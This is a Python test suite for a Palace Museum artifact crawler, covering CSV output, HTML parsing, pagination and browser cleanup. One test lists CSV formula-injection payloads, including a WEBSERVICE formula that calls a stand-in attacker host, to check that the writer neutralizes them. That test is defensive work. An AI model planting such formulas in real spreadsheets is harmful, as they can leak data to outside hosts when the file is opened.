import csv
import os
from pathlib import Path
import subprocess
import sys
import tempfile
import unittest
from unittest.mock import patch

from bs4 import BeautifulSoup

from palace_museum_crawler import artifact_data_manager, artifact_details_crawler, csv_writer
from palace_museum_crawler import cli as crawler_cli
from palace_museum_crawler.artifact_types import class_mapping, type_mapping


class CsvWriterTests(unittest.TestCase):
    def test_appends_rows_and_writes_header_once(self):
        with tempfile.TemporaryDirectory() as temp_dir:
            first = class_mapping['ceramics']()
            first.update_info('文物名称', '器物一')
            second = class_mapping['ceramics']()
            second.update_info('文物名称', '器物二')

            output_path = csv_writer.append_artifact(temp_dir, first)
            csv_writer.append_artifact(temp_dir, second)

            with output_path.open(newline='', encoding='utf-8') as output_file:
                rows = list(csv.reader(output_file))

        self.assertEqual(rows[0], list(class_mapping['ceramics']().info))
        self.assertEqual([row[0] for row in rows[1:]], ['器物一', '器物二'])

    def test_neutralizes_formula_prefixes_after_leading_whitespace(self):
        unsafe_values = [
            '=WEBSERVICE("https://attacker.example")',
            '+SUM(1,1)',
            '-2+3',
            '@SUM(1,1)',
            '\t=FORMULA()',
            '\r=FORMULA()',
            '\n=FORMULA()',
            ' \u00a0=FORMULA()',
            '\u2003@FORMULA()',
        ]

        with tempfile.TemporaryDirectory() as temp_dir:
            for value in unsafe_values:
                artifact = class_mapping['ceramics']()
                artifact.update_info('文物名称', value)
                output_path = csv_writer.append_artifact(temp_dir, artifact)

            with output_path.open(newline='', encoding='utf-8') as output_file:
                rows = list(csv.reader(output_file))

        self.assertEqual(
            [row[0] for row in rows[1:]],
            ["'" + value for value in unsafe_values],
        )

    def test_preserves_non_formula_cell_values(self):
        safe_values = ['', '器物一', '  清代', 'https://images.example/item.jpg']

        with tempfile.TemporaryDirectory() as temp_dir:
            for value in safe_values:
                artifact = class_mapping['ceramics']()
                artifact.update_info('文物名称', value)
                output_path = csv_writer.append_artifact(temp_dir, artifact)

            with output_path.open(newline='', encoding='utf-8') as output_file:
                rows = list(csv.reader(output_file))

        self.assertEqual([row[0] for row in rows[1:]], safe_values)

    def test_rejects_artifacts_without_a_category(self):
        with tempfile.TemporaryDirectory() as temp_dir:
            with self.assertRaisesRegex(ValueError, 'Unsupported artifact type'):
                csv_writer.append_artifact(temp_dir, object())


class ArtifactProcessingTests(unittest.TestCase):
    def test_detail_row_is_parsed_and_written_to_csv(self):
        row = BeautifulSoup(
            '<tr><td>器物</td><td>清</td><td>分类</td><td>窑口</td>'
            '<td><img src="/Uploads/Picture/test.jpg"></td></tr>',
            'html.parser',
        ).tr
        driver = type('Driver', (), {
            'page_source': '<div class="content_edit"><p>测试简介</p></div>'
        })()
        old_driver = artifact_details_crawler.global_driver
        old_counts = (
            artifact_details_crawler.artifact_total_num,
            artifact_details_crawler.artifact_num,
            artifact_details_crawler.ancient_num,
        )
        artifact_details_crawler.set_global_driver(driver)
        artifact_details_crawler.current_artifact_type = 'ceramics'
        artifact_details_crawler.ancient_text = None
        artifact_details_crawler.artifact_total_num = 0
        artifact_details_crawler.artifact_num = 0
        artifact_details_crawler.ancient_num = 0
        append_artifact = csv_writer.append_artifact

        try:
            with tempfile.TemporaryDirectory() as temp_dir:
                with patch.object(
                    artifact_details_crawler.csv_writer,
                    'append_artifact',
                    side_effect=lambda folder, item: append_artifact(
                        Path(temp_dir) / folder, item
                    ),
                ):
                    artifact_details_crawler.process_artifact_details(row, 1, 1)

                output_path = Path(temp_dir) / 'crawled_csv' / 'ceramics.csv'
                with output_path.open(newline='', encoding='utf-8') as output_file:
                    rows = list(csv.reader(output_file))

            self.assertEqual(rows[1][0:2], ['器物', '清'])
            self.assertEqual(
                rows[1][2], 'https://www.dpm.org.cn/Uploads/Picture/test.jpg'
            )
            self.assertEqual(rows[1][-1], '测试简介')
        finally:
            artifact_details_crawler.set_global_driver(old_driver)
            (
                artifact_details_crawler.artifact_total_num,
                artifact_details_crawler.artifact_num,
                artifact_details_crawler.ancient_num,
            ) = old_counts

    def test_absolute_image_urls_are_preserved(self):
        row = BeautifulSoup(
            '<tr><td>器物</td><td>明</td><td>分类</td><td>窑口</td>'
            '<td><img src="https://images.example/item.jpg"></td></tr>',
            'html.parser',
        ).tr

        artifact = artifact_data_manager.extract_table_info(
            row, 'ceramics', '简介', 1, 1, 1, 1
        )

        self.assertEqual(artifact.info['图片链接'], 'https://images.example/item.jpg')

    def test_category_mappings_are_complete_and_consistent(self):
        self.assertEqual(set(class_mapping), set(type_mapping))

    def test_missing_page_number_is_reported(self):
        old_driver = artifact_details_crawler.global_driver
        artifact_details_crawler.set_global_driver(
            type('Driver', (), {'page_source': '<html></html>'})()
        )
        try:
            with self.assertRaisesRegex(ValueError, 'current page number'):
                artifact_details_crawler.extract_page_number()
        finally:
            artifact_details_crawler.set_global_driver(old_driver)

    def test_next_page_returns_false_when_no_next_link_exists(self):
        old_driver = artifact_details_crawler.global_driver
        artifact_details_crawler.set_global_driver(
            type('Driver', (), {'find_elements': lambda *_args: []})()
        )
        try:
            self.assertFalse(artifact_details_crawler.click_next_page())
        finally:
            artifact_details_crawler.set_global_driver(old_driver)

    def test_detail_tab_is_closed_when_page_load_fails(self):
        class FakeSwitchTo:
            def __init__(self, driver):
                self.driver = driver

            def window(self, handle):
                self.driver.current_window_handle = handle

        class FakeDriver:
            def __init__(self):
                self.current_window_handle = 'listing'
                self.window_handles = ['listing']
                self.switch_to = FakeSwitchTo(self)
                self.close_count = 0

            def execute_script(self, _script):
                self.window_handles.append('detail')

            def get(self, _url):
                raise RuntimeError('simulated detail-page failure')

            def close(self):
                self.close_count += 1
                self.window_handles.pop()

        driver = FakeDriver()
        old_driver = artifact_details_crawler.global_driver
        artifact_details_crawler.set_global_driver(driver)
        row = BeautifulSoup(
            '<tr><td><a href="/collection/ceramics/123">详情</a></td></tr>',
            'html.parser',
        ).tr
        try:
            with (
                patch('palace_museum_crawler.artifact_details_crawler.time.sleep'),
                self.assertRaisesRegex(RuntimeError, 'simulated detail-page failure'),
            ):
                artifact_details_crawler.process_artifact_row(row, 1, 1)

            self.assertEqual(driver.current_window_handle, 'listing')
            self.assertEqual(driver.close_count, 1)
            self.assertEqual(driver.window_handles, ['listing'])
        finally:
            artifact_details_crawler.set_global_driver(old_driver)


class EntryPointTests(unittest.TestCase):
    def test_import_does_not_start_browser_or_create_runtime_files(self):
        project_root = Path(__file__).resolve().parents[1]
        environment = os.environ.copy()
        environment['PYTHONPATH'] = str(project_root)

        with tempfile.TemporaryDirectory() as temp_dir:
            subprocess.run(
                [
                    sys.executable,
                    '-c',
                    'import palace_museum_crawler; import process_crawler',
                ],
                cwd=temp_dir,
                env=environment,
                check=True,
                capture_output=True,
                text=True,
            )
            self.assertEqual(list(Path(temp_dir).iterdir()), [])

    def test_browser_is_closed_when_startup_fails(self):
        class FakeDriver:
            quit_called = False

            def get(self, _url):
                raise RuntimeError('simulated startup failure')

            def quit(self):
                self.quit_called = True

        driver = FakeDriver()
        with (
            patch('palace_museum_crawler.cli.logging.basicConfig'),
            patch('palace_museum_crawler.cli.webdriver.Chrome', return_value=driver),
            patch(
                'palace_museum_crawler.cli.artifact_details_crawler.set_global_driver'
            ),
            patch('palace_museum_crawler.cli.time.sleep'),
            self.assertRaisesRegex(RuntimeError, 'simulated startup failure'),
        ):
            crawler_cli.main()

        self.assertTrue(driver.quit_called)


if __name__ == '__main__':
    unittest.main()
